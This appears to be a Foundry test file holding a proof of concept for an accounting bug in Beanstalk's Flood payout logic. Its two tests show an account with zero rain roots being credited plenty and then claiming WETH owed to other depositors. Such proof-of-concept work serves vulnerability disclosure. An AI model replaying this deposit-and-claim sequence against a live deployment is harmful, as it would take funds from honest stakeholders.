// SPDX-License-Identifier: MIT
pragma solidity >=0.6.0 <0.9.0;
pragma abicoder v2;

import {FloodTest} from "test/foundry/sun/Flood.t.sol";
import {IERC20} from "contracts/interfaces/basin/IWell.sol";

/**
 * @title BS01FloodPlentyPoC
 * @notice Proof-of-concept for BS-01: `LibFlood.balanceOfPlenty` credits Flood
 *         (Season-of-Plenty) proceeds on an account's *current* roots in its
 *         `lastRain == 0` fallback branch (LibFlood.sol:221-225), WITHOUT the
 *         germinating-roots deduction that the parallel `rainRoots` branch
 *         applies (LibFlood.sol:157-166).
 *
 *         Because `LibSilo._mow` runs `endAccountGermination` (line 454) BEFORE
 *         `LibFlood.handleRainAndSops` (line 471), a deposit made one season
 *         before rain starts — and therefore excluded from the `rain.roots`
 *         snapshot that sizes the WETH payout pool — is nevertheless credited
 *         full plenty when the depositor first mows after the SOP.
 *
 *         Result: total booked plenty exceeds the minted WETH pool
 *         (`plentyPerSopToken`), so the surplus is stolen from honest
 *         stalkholders and the last honest `claimPlenty` reverts on the checked
 *         subtraction in `ClaimFacet._claimPlenty` (`plentyPerSopToken -= plenty`).
 *
 *         Inherits `FloodTest` to reuse its exact setUp (users[1]/users[2] are
 *         honest, fully-germinated snapshot holders) and helpers. Compare with
 *         `FloodTest.testGerminationRainRoots`, which already asserts
 *         `balanceOfRainRoots(users[3]) == 0` for this scenario but never checks
 *         `balanceOfPlenty`.
 *
 *         Run:  cd protocol && forge test --match-test test_PoC_BS01 -vvv
 *         (this contract inherits FloodTest, so filter by test name to avoid
 *          re-running the inherited FloodTest cases.)
 */
contract BS01FloodPlentyPoC is FloodTest {
    /**
     * @notice CORE BUG + OVER-ALLOCATION (robust; no magnitude tuning needed).
     *         An attacker who deposits one season before rain is credited plenty
     *         despite ZERO rain roots, and the sum of booked plenty exceeds the
     *         WETH the Flood actually minted (protocol insolvency by construction).
     */
    function test_PoC_BS01_germinatingRootsBookPlentyWithoutRainRoots() public {
        address attacker = users[3];

        // Attacker deposits ONE season before rain -> deposit is germinating at the
        // rain.roots snapshot, so it must receive ZERO Flood proceeds.
        bean.mint(attacker, 50_000e6);
        vm.prank(attacker);
        bean.approve(BEANSTALK, type(uint256).max);
        vm.prank(attacker);
        bs.deposit(BEAN, 50_000e6, 0);

        // Push the BEAN:ETH well above peg so a Season of Plenty occurs while raining.
        setReserves(BEAN_ETH_WELL, 1000000e6, 1100e18);
        setInstantaneousReserves(BEAN_ETH_WELL, 1000000e6, 1100e18);

        season.rainSunrise(); // rain starts; attacker deposit still germinating -> excluded from rain.roots
        season.rainSunrise(); // Flood/SOP: mints WETH, sized to rain.roots (which EXCLUDES the attacker)

        // WETH the Flood actually minted (the entire payout pool), captured before any claim.
        uint256 wethPool = IERC20(WETH).balanceOf(BEANSTALK);
        assertGt(wethPool, 0, "precondition: a Season of Plenty must have occurred");

        // Attacker mows AFTER the SOP, having never mowed during rain
        // (lastRain stays 0 -> balanceOfPlenty takes the buggy Block B path).
        bs.mow(attacker, BEAN);

        // The protocol CORRECTLY gives the attacker zero rain roots...
        assertEq(bs.balanceOfRainRoots(attacker), 0, "attacker rain roots should be 0");

        // ...yet BS-01 books the attacker nonzero plenty on its (just-germinated) current roots.
        uint256 attackerPlenty = bs.balanceOfPlenty(attacker, BEAN_ETH_WELL);
        emit log_named_uint("attacker rain roots (should fund plenty)", bs.balanceOfRainRoots(attacker));
        emit log_named_uint("attacker booked plenty (unbacked)      ", attackerPlenty);
        assertGt(attackerPlenty, 0, "BS-01: attacker booked plenty despite 0 rain roots");

        // Over-allocation: sum of booked plenty exceeds the minted WETH pool.
        bs.mow(users[1], BEAN);
        bs.mow(users[2], BEAN);
        uint256 totalBooked = attackerPlenty +
            bs.balanceOfPlenty(users[1], BEAN_ETH_WELL) +
            bs.balanceOfPlenty(users[2], BEAN_ETH_WELL);

        emit log_named_uint("WETH minted by flood (payout pool)     ", wethPool);
        emit log_named_uint("total booked plenty (all accounts)     ", totalBooked);
        assertGt(
            totalBooked,
            wethPool,
            "BS-01: total booked plenty exceeds minted WETH -> protocol insolvent for Flood claims"
        );
    }

    /**
     * @notice REALIZED THEFT + CLAIM DoS.
     *         The attacker claims WETH it is not entitled to, leaving the pool
     *         unable to cover the honest snapshot stalkholders.
     * @dev Uses a modest attacker deposit so the attacker's own claim is covered
     *      by the pool (a larger deposit makes even the attacker's claim underflow
     *      at ClaimFacet._claimPlenty, which equally proves the accounting is broken).
     */
    function test_PoC_BS01_realizedTheftAndClaimDoS() public {
        address attacker = users[3];

        bean.mint(attacker, 1_000e6); // modest: comparable to a single honest holder
        vm.prank(attacker);
        bean.approve(BEANSTALK, type(uint256).max);
        vm.prank(attacker);
        bs.deposit(BEAN, 1_000e6, 0);

        setReserves(BEAN_ETH_WELL, 1000000e6, 1100e18);
        setInstantaneousReserves(BEAN_ETH_WELL, 1000000e6, 1100e18);
        season.rainSunrise();
        season.rainSunrise();

        bs.mow(attacker, BEAN);
        bs.mow(users[1], BEAN);
        bs.mow(users[2], BEAN);

        uint256 honestOwed = bs.balanceOfPlenty(users[1], BEAN_ETH_WELL) +
            bs.balanceOfPlenty(users[2], BEAN_ETH_WELL);

        // Attacker (0 rain roots) claims first and extracts WETH.
        assertEq(bs.balanceOfRainRoots(attacker), 0, "attacker has 0 rain roots");
        vm.prank(attacker);
        bs.claimPlenty(BEAN_ETH_WELL, 0);
        uint256 stolen = IERC20(WETH).balanceOf(attacker);
        emit log_named_uint("WETH stolen by attacker (0 rain roots) ", stolen);
        assertGt(stolen, 0, "BS-01: attacker extracted WETH despite 0 rain roots");

        // The protocol can no longer cover the honest holders it actually owes.
        uint256 remaining = IERC20(WETH).balanceOf(BEANSTALK);
        emit log_named_uint("WETH remaining in Beanstalk            ", remaining);
        emit log_named_uint("WETH still owed to honest holders      ", honestOwed);
        assertLt(
            remaining,
            honestOwed,
            "BS-01: honest holders owed more WETH than remains -> theft realized / claim DoS"
        );
    }
}
